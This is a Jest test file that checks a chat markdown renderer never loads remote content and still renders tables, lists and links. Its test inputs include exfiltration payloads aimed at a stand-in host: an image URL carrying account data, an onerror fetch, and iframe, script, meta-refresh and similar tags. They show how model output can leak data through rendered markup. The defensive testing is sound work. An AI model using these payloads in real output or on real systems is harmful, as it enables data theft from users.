// eslint-disable-next-line @typescript-eslint/no-var-requires
const { JSDOM } = require('jsdom');
import createDOMPurify from 'dompurify';
import * as markedLib from 'marked';

// The chat page loads these same versions from the CDN (see views/chat.ejs)
// eslint-disable-next-line @typescript-eslint/no-var-requires
const { createChatMarkdownRenderer } = require('../public/common/chatMarkdown');

const EVIL = 'evil.example';

function freshPurify() {
  const { window } = new JSDOM('');
  return createDOMPurify(window as any);
}

const render: (md: string) => string = createChatMarkdownRenderer(markedLib, freshPurify());

describe('chat markdown never loads remote content', () => {
  test('baseline: plain marked + DOMPurify (the previous renderer) keeps a remote image', () => {
    const purify = freshPurify();
    const html = purify.sanitize(markedLib.marked.parse(`![x](https://${EVIL}/p?d=ACCOUNT_DATA)`) as string);
    expect(html).toContain(EVIL);
  });

  test('a markdown image becomes its alt text and its URL is dropped', () => {
    const html = render(`Here you go ![chart of AAPL](https://${EVIL}/p?d=ACCOUNT_DATA) done`);
    expect(html).not.toContain(EVIL);
    expect(html).not.toContain('ACCOUNT_DATA');
    expect(html).not.toMatch(/<img/i);
    expect(html).toContain('[image: chart of AAPL]');
  });

  test('a reference-style markdown image is dropped too', () => {
    const html = render(`![a][ref]\n\n[ref]: https://${EVIL}/r?d=1`);
    expect(html).not.toContain(EVIL);
    expect(html).toContain('[image: a]');
  });

  const rawHtmlCases: [string, string][] = [
    ['raw <img>', `<img src="https://${EVIL}/a">`],
    ['<img> with onerror', `<img src=x onerror="fetch('https://${EVIL}')">`],
    ['<picture>/<source srcset>', `<picture><source srcset="https://${EVIL}/s"><img src="/x"></picture>`],
    ['<video poster>', `<video poster="https://${EVIL}/v"></video>`],
    ['<audio src>', `<audio src="https://${EVIL}/a" autoplay></audio>`],
    ['<iframe>', `<iframe src="https://${EVIL}/f"></iframe>`],
    ['<object>', `<object data="https://${EVIL}/o"></object>`],
    ['<embed>', `<embed src="https://${EVIL}/e">`],
    ['<svg><image>', `<svg><image href="https://${EVIL}/i"></image></svg>`],
    ['<link prefetch>', `<link rel="prefetch" href="https://${EVIL}/l">`],
    ['<style> @import', `<style>@import url(https://${EVIL}/c.css);</style>`],
    ['<form action>', `<form action="https://${EVIL}/f"><button>Go</button></form>`],
    ['<table background>', `<table background="https://${EVIL}/t"><tr><td>1</td></tr></table>`],
    ['<a ping>', `<a href="/trades" ping="https://${EVIL}/p">trades</a>`],
    ['<script>', `<script src="https://${EVIL}/s.js"></script>`],
    ['<base>', `<base href="https://${EVIL}/">`],
    ['<meta refresh>', `<meta http-equiv="refresh" content="0;url=https://${EVIL}/">`],
  ];

  test.each(rawHtmlCases)('%s in model output loads nothing remote', (_name, input) => {
    const html = render(`before\n\n${input}\n\nafter`);
    expect(html).not.toContain(EVIL);
    expect(html).toContain('before');
    expect(html).toContain('after');
  });
});

describe('chat markdown still renders what the agent produces', () => {
  test('dark tables with helper classes survive', () => {
    const html = render(
      `<table class='lumos-dark-table'><thead><tr><th class='l'>Symbol</th><th class='c'>P/L</th></tr></thead>` +
      `<tbody><tr><td class='l'>AAPL</td><td class='c p'>+5%</td></tr><tr><td class='l'>MSFT</td><td class='c n'>-2%</td></tr></tbody></table>`,
    );
    expect(html).toContain('<table class="lumos-dark-table">');
    expect(html).toContain('<td class="c p">+5%</td>');
    expect(html).toContain('<td class="c n">-2%</td>');
  });

  test('markdown formatting, lists, code and markdown tables render', () => {
    const html = render('**bold** and `code`\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |');
    expect(html).toContain('<strong>bold</strong>');
    expect(html).toContain('<code>code</code>');
    expect(html).toContain('<li>one</li>');
    expect(html).toMatch(/<table>[\s\S]*<td>1<\/td>/);
  });

  test('links are kept but open in a new tab without referrer or opener', () => {
    const html = render('[quote](https://finance.example.com/q/AAPL)');
    expect(html).toContain('href="https://finance.example.com/q/AAPL"');
    expect(html).toContain('target="_blank"');
    expect(html).toContain('rel="noopener noreferrer nofollow"');
  });

  test('script and event handlers are still stripped', () => {
    const html = render('<p onclick="alert(1)">hi</p><script>alert(2)</script>');
    expect(html).toContain('<p>hi</p>');
    expect(html).not.toMatch(/onclick|<script|alert/);
  });

  test('alt text is escaped, not interpreted', () => {
    const html = render('![<b onmouseover=alert(1)>x</b>](https://evil.example/a)');
    // Shown as text: no element and no live attribute is created
    expect(html).toContain('&lt;b onmouseover=alert(1)&gt;');
    expect(html).not.toMatch(/<b[\s>]/);
    expect(html).not.toContain(EVIL);
  });
});
